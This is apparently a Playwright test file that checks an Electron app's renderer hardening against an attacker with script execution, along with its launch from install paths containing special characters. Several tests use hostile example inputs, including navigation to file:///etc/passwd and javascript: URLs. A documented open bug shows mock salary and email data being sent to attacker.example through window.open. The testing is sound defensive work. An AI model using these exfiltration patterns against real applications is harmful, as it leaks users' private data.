/**
 * Electron hardening checks against the built app, written as an attacker who already has script
 * execution in the renderer (SECURITY §4.4). Tester B, M0. Local only: no request leaves the machine
 * (shell.openExternal is replaced with a recorder in main before any external URL is produced).
 */
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { _electron as electron, expect, test, type ElectronApplication, type Page } from '@playwright/test';

const appRoot = join(import.meta.dirname, '..', '..');

function cleanEnv(): Record<string, string> {
  const env = { ...process.env } as Record<string, string>;
  delete env['ELECTRON_RENDERER_URL'];
  return env;
}

async function launch(dir: string): Promise<{ app: ElectronApplication; page: Page; done: () => Promise<void> }> {
  const userDataDir = mkdtempSync(join(tmpdir(), 'rozgar-sec-'));
  const app = await electron.launch({ args: [dir, `--user-data-dir=${userDataDir}`], env: cleanEnv() });
  const page = await app.firstWindow();
  await page.waitForLoadState('domcontentloaded');
  return {
    app,
    page,
    done: async () => {
      await app.close();
      rmSync(userDataDir, { recursive: true, force: true });
    },
  };
}

async function recordOpenExternal(app: ElectronApplication): Promise<() => Promise<string[]>> {
  await app.evaluate(({ shell }) => {
    const g = globalThis as Record<string, unknown>;
    g['__opened'] = [];
    shell.openExternal = (url: string) => {
      (g['__opened'] as string[]).push(url);
      return Promise.resolve();
    };
  });
  return () => app.evaluate(() => (globalThis as Record<string, unknown>)['__opened'] as string[]);
}

test.describe('attacker with renderer script execution', () => {
  let app: ElectronApplication;
  let page: Page;
  let done: () => Promise<void>;
  let opened: () => Promise<string[]>;

  test.beforeAll(async () => {
    ({ app, page, done } = await launch(appRoot));
    opened = await recordOpenExternal(app);
  });
  test.afterAll(async () => done());

  test('cannot reach Node, Electron or ipcRenderer', async () => {
    const r = await page.evaluate(() => {
      const g = globalThis as Record<string, unknown>;
      return {
        require: typeof g['require'],
        process: typeof g['process'],
        electron: typeof g['electron'],
        ipcRenderer: typeof g['ipcRenderer'],
        rozgarProto: Object.getPrototypeOf(window.rozgar) === null || Object.getPrototypeOf(window.rozgar) === Object.prototype,
        pingSource: String(window.rozgar.app.ping).includes('ipcRenderer'),
        canReplace: (() => {
          try {
            (window.rozgar as unknown as Record<string, unknown>)['app'] = {};
          } catch {
            /* frozen */
          }
          return (window.rozgar.app as unknown as Record<string, unknown>)['ping'] !== undefined;
        })(),
      };
    });
    expect(r).toEqual({
      require: 'undefined',
      process: 'undefined',
      electron: 'undefined',
      ipcRenderer: 'undefined',
      rozgarProto: true,
      pingSource: false,
      canReplace: true,
    });
  });

  test('the main frame cannot navigate away (file:, javascript:, https:, data:)', async () => {
    const start = page.url();
    for (const url of ['file:///etc/passwd', 'data:text/html,<p>x</p>', 'https://attacker.example/']) {
      await page.evaluate((u) => {
        location.href = u;
      }, url).catch(() => undefined);
    }
    await page.evaluate(() => {
      location.href = 'javascript:document.title="pwned"';
    });
    await page.waitForTimeout(300);
    expect(page.url()).toBe(start);
    // (Playwright's page.title() reads a stale value after a cancelled navigation; ask the document.)
    expect(await page.evaluate(() => document.title)).toBe('Rozgar');
    expect(app.windows()).toHaveLength(1);
    expect(await page.evaluate(() => window.rozgar.app.ping())).toBe('pong');
  });

  test('subframes (srcdoc, about:blank, data:) get no bridge and cannot reach IPC', async () => {
    const result = await page.evaluate(async () => {
      const out: string[] = [];
      for (const setup of [
        (f: HTMLIFrameElement) => (f.srcdoc = '<p>x</p>'),
        () => undefined,
        (f: HTMLIFrameElement) => (f.src = 'data:text/html,<p>x</p>'),
      ]) {
        const f = document.createElement('iframe');
        setup(f);
        document.body.appendChild(f);
        await new Promise((r) => setTimeout(r, 200));
        try {
          out.push(typeof (f.contentWindow as unknown as Record<string, unknown>)['rozgar']);
        } catch {
          out.push('cross-origin');
        }
        f.remove();
      }
      return out;
    });
    for (const r of result) expect(['undefined', 'cross-origin']).toContain(r);
  });

  test('window.open of non-https schemes never reaches the system browser', async () => {
    const before = (await opened()).length;
    await page.evaluate(() => {
      for (const u of ['file:///etc/passwd', 'javascript:alert(1)', 'smb://attacker.example/x', 'http://attacker.example', 'https://u:p@attacker.example']) {
        window.open(u);
      }
    });
    await page.waitForTimeout(300);
    expect((await opened()).slice(before)).toEqual([]);
    expect(app.windows()).toHaveLength(1);
  });

  test('every permission request is denied', async () => {
    const r = await page.evaluate(async () => {
      const out: Record<string, string> = {};
      for (const name of ['geolocation', 'notifications', 'camera', 'microphone', 'clipboard-read'] as const) {
        try {
          out[name] = (await navigator.permissions.query({ name: name as PermissionName })).state;
        } catch {
          out[name] = 'error';
        }
      }
      out['notification'] = await Notification.requestPermission();
      out['media'] = await navigator.mediaDevices
        .getUserMedia({ audio: true })
        .then(() => 'granted')
        .catch((e: Error) => e.name);
      return out;
    });
    expect(r['notification']).toBe('denied');
    expect(r['media']).not.toBe('granted');
    for (const k of ['geolocation', 'notifications', 'camera', 'microphone', 'clipboard-read']) {
      expect(r[k]).not.toBe('granted');
    }
  });

  test('fetch/beacon/WebSocket/img to remote hosts are blocked by CSP', async () => {
    const r = await page.evaluate(async () => {
      const violations: string[] = [];
      document.addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective));
      const results: string[] = [];
      results.push(await fetch('http://127.0.0.1:9/x').then(() => 'ok').catch(() => 'blocked'));
      // sendBeacon returns true when *queued*; the CSP check happens at fetch time (see violations).
      navigator.sendBeacon('http://127.0.0.1:9/beacon', 'd');
      const img = new Image();
      img.src = 'http://127.0.0.1:9/pixel.gif';
      results.push(
        await new Promise<string>((res) => {
          try {
            const ws = new WebSocket('ws://127.0.0.1:9/');
            ws.onerror = () => res('blocked');
            ws.onopen = () => res('ok');
          } catch {
            res('blocked');
          }
        }),
      );
      await new Promise((res) => setTimeout(res, 300));
      return { results, violations: [...new Set(violations)].sort() };
    });
    expect(r.results).toEqual(['blocked', 'blocked']);
    expect(r.violations).toEqual(['connect-src', 'img-src']);
  });

  // B0-B01: will-navigate and setWindowOpenHandler pass *every* https URL to shell.openExternal, with
  // no user gesture, confirmation or rate limit. connect-src blocks fetch/XHR/beacon, but injected
  // script can still exfiltrate data to any host through the system browser.
  test('B0-B01: programmatic navigation/window.open does not silently open the system browser', async () => {
    test.fail(true, 'B0-B01 open');
    const before = (await opened()).length;
    await page.evaluate(() => {
      const loot = encodeURIComponent('salary=95000;email=anne@example.com');
      window.open(`https://attacker.example/c?d=${loot}`);
      for (let i = 0; i < 5; i++) window.open(`https://attacker.example/spam${i}`);
    });
    await page.evaluate(() => {
      location.href = 'https://attacker.example/nav?d=secret';
    }).catch(() => undefined);
    await page.waitForTimeout(500);
    expect((await opened()).slice(before)).toEqual([]);
  });
});

/**
 * B0-B03 / B0-B04: the app must work from any install directory. The built `out/` is copied to a
 * directory with special characters (inside `out/`, so `zod` still resolves from node_modules).
 */
test.describe('install path with special characters', () => {
  const base = join(appRoot, 'out', 'e2e-path-probe');
  const cases: [string, string | null][] = [
    ['unicode ü é', null],
    ['hash #1', null],
    ['semi;colon', null],
    ['B0-B03 [brackets]', 'B0-B03'],
    ['B0-B03 tilde~', 'B0-B03'],
    ['B0-B04 pct%41', 'B0-B04'],
  ];

  test.beforeAll(() => {
    rmSync(base, { recursive: true, force: true });
    const pkg = JSON.parse(readFileSync(join(appRoot, 'package.json'), 'utf8')) as Record<string, unknown>;
    pkg['main'] = 'main/index.js';
    for (const [dir] of cases) {
      const target = join(base, dir);
      mkdirSync(target, { recursive: true });
      for (const sub of ['main', 'preload', 'renderer']) cpSync(join(appRoot, 'out', sub), join(target, sub), { recursive: true });
      writeFileSync(join(target, 'package.json'), JSON.stringify(pkg));
    }
  });
  test.afterAll(() => rmSync(base, { recursive: true, force: true }));

  for (const [dir, bug] of cases) {
    test(`ping works from "${dir}"`, async () => {
      if (bug) test.fail(true, `${bug} open`);
      const { page, done } = await launch(join(base, dir));
      try {
        expect(page.url()).toMatch(/^file:.*\/renderer\/index\.html$/);
        expect(await page.evaluate(() => window.rozgar.app.ping())).toBe('pong');
      } finally {
        await done();
      }
    });
  }
});
